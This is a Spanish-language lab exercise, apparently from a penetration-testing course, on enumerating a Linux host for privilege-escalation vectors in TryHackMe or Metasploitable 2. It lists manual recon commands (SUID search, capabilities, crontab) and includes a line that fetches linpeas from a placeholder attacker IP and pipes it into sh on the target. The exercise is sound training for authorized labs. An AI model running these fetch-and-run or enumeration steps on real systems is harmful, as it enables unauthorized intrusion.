# 🏋️ Ejercicio 01: Enumeración para escalar

**Tiempo:** 55 min · **Blanco:** sala de Linux PrivEsc (TryHackMe) o Metasploitable 2

> ⚖️ Solo tus VMs o salas autorizadas.

---

## 🎯 Objetivo

Enumerar un sistema a mano y con linpeas para encontrar vectores.

## Paso 1: Enumeración manual

Con una shell en el objetivo:

```bash
id
sudo -l
uname -a
cat /etc/os-release
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab
ls -la /home
```

**Responde:**
- ¿Qué de lo anterior apunta a un posible vector?

## Paso 2: Transferir linpeas

```bash
# En tu Kali
python3 -m http.server 8000
# En el objetivo
curl http://TU_IP:8000/linpeas.sh | sh | tee linpeas.out
```

**Responde:**
- ¿Qué resaltó linpeas en rojo/amarillo? ¿Coincide con tu enumeración manual?

## Paso 3: pspy (tareas ocultas)

```bash
./pspy64
```

**Responde:**
- ¿Viste procesos o cron ejecutados por root?

## Paso 4: Prioriza vectores

**Responde:**
- Lista los vectores candidatos en orden: ¿cuál intentarías primero y por qué (facilidad, menor riesgo)?

---

## ✅ Al terminar

- [ ] Enumeré a mano y con linpeas
- [ ] Usé pspy para ver tareas de root
- [ ] Tengo una lista priorizada de vectores

[← Teoría](../1-teoria/04-automatizacion-metodologia.md) · [Siguiente: sudo y SUID →](02-sudo-suid.md)